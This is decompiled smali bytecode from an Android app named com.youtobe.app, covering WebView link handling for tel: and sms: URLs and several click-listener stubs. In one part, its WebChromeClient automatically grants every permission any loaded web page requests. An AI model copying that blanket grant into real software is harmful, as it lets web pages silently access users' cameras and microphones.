.method public shouldOverrideUrlLoading(Landroid/webkit/WebView;Landroid/webkit/WebResourceRequest;)Z
    .registers 5

    .line 926
    invoke-interface {p2}, Landroid/webkit/WebResourceRequest;->getUrl()Landroid/net/Uri;

    move-result-object p1

    invoke-virtual {p1}, Landroid/net/Uri;->toString()Ljava/lang/String;

    move-result-object p1

    .line 927
    const-string p2, "tel:"

    invoke-virtual {p1, p2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result p2

    const/4 v0, 0x1

    if-eqz p2, :cond_22

    .line 928
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$3;->this$0:Lcom/youtobe/app/MainActivity;

    new-instance p2, Landroid/content/Intent;

    const-string v1, "android.intent.action.DIAL"

    invoke-static {p1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object p1

    invoke-direct {p2, v1, p1}, Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V

    invoke-virtual {p0, p2}, Lcom/youtobe/app/MainActivity;->startActivity(Landroid/content/Intent;)V

    return v0

    .line 931
    :cond_22
    const-string p2, "sms:"

    invoke-virtual {p1, p2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result p2

    if-eqz p2, :cond_3b

    .line 932
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$3;->this$0:Lcom/youtobe/app/MainActivity;

    new-instance p2, Landroid/content/Intent;

    const-string v1, "android.intent.action.SENDTO"

    invoke-static {p1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object p1

    invoke-direct {p2, v1, p1}, Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V

    invoke-virtual {p0, p2}, Lcom/youtobe/app/MainActivity;->startActivity(Landroid/content/Intent;)V

    return v0

    :cond_3b
    const/4 p0, 0x0

    return p0
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass4 (com.youtobe.app.MainActivity$4)
.class Lcom/youtobe/app/MainActivity$4;
.super Landroid/webkit/WebChromeClient;
.source "MainActivity.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/youtobe/app/MainActivity;->setupWebView()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 971
    iput-object p1, p0, Lcom/youtobe/app/MainActivity$4;->this$0:Lcom/youtobe/app/MainActivity;

    invoke-direct {p0}, Landroid/webkit/WebChromeClient;-><init>()V

    return-void
.end method

.method static synthetic lambda$onPermissionRequest$0(Landroid/webkit/PermissionRequest;)V
    .registers 2

    .line 974
    invoke-virtual {p0}, Landroid/webkit/PermissionRequest;->getResources()[Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p0, v0}, Landroid/webkit/PermissionRequest;->grant([Ljava/lang/String;)V

    return-void
.end method


# virtual methods
.method public onPermissionRequest(Landroid/webkit/PermissionRequest;)V
    .registers 3

    .line 974
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$4;->this$0:Lcom/youtobe/app/MainActivity;

    new-instance v0, Lcom/youtobe/app/MainActivity$4$0;

    invoke-direct {v0, p1}, Lcom/youtobe/app/MainActivity$4$0;-><init>(Landroid/webkit/PermissionRequest;)V

    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->runOnUiThread(Ljava/lang/Runnable;)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass4.AnonymousClass0 (com.youtobe.app.MainActivity$4$0)
.class public final synthetic Lcom/youtobe/app/MainActivity$4$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Landroid/webkit/PermissionRequest;


# direct methods
.method public synthetic constructor <init>(Landroid/webkit/PermissionRequest;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$4$0;->f$0:Landroid/webkit/PermissionRequest;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$4$0;->f$0:Landroid/webkit/PermissionRequest;

    invoke-static {p0}, Lcom/youtobe/app/MainActivity$4;->lambda$onPermissionRequest$0(Landroid/webkit/PermissionRequest;)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass5 (com.youtobe.app.MainActivity$5)
.class public final synthetic Lcom/youtobe/app/MainActivity$5;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/view/View$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$5;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/view/View;)V
    .registers 2

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$5;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->lambda$uiInit$0$com-youtobe-app-MainActivity(Landroid/view/View;)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass6 (com.youtobe.app.MainActivity$6)
.class public final synthetic Lcom/youtobe/app/MainActivity$6;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/view/View$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$6;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/view/View;)V
    .registers 2

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$6;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->lambda$uiInit$10$com-youtobe-app-MainActivity(Landroid/view/View;)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass7 (com.youtobe.app.MainActivity$7)
.class public final synthetic Lcom/youtobe/app/MainActivity$7;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/view/View$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$7;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/view/View;)V
    .registers 2

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$7;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->lambda$uiInit$11$com-youtobe-app-MainActivity(Landroid/view/View;)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass8 (com.youtobe.app.MainActivity$8)
.class public final synthetic Lcom/youtobe/app/MainActivity$8;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/view/View$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$8;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/view/View;)V
    .registers 2

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$8;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->lambda$uiInit$1$com-youtobe-app-MainActivity(Landroid/view/View;)V

    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass9 (com.youtobe.app.MainActivity$9)
.class public final synthetic Lcom/youtobe/app/MainActivity$9;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/view/View$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/MainActivity$9;->f$0:Lcom/youtobe/app/MainActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/view/View;)V
    .registers 2

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/MainActivity$9;->f$0:Lcom/youtobe/app/MainActivity;

    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->lambda$uiInit$2$com-youtobe-app-MainActivity(Landroid/view/View;)V

    return-void
.end method
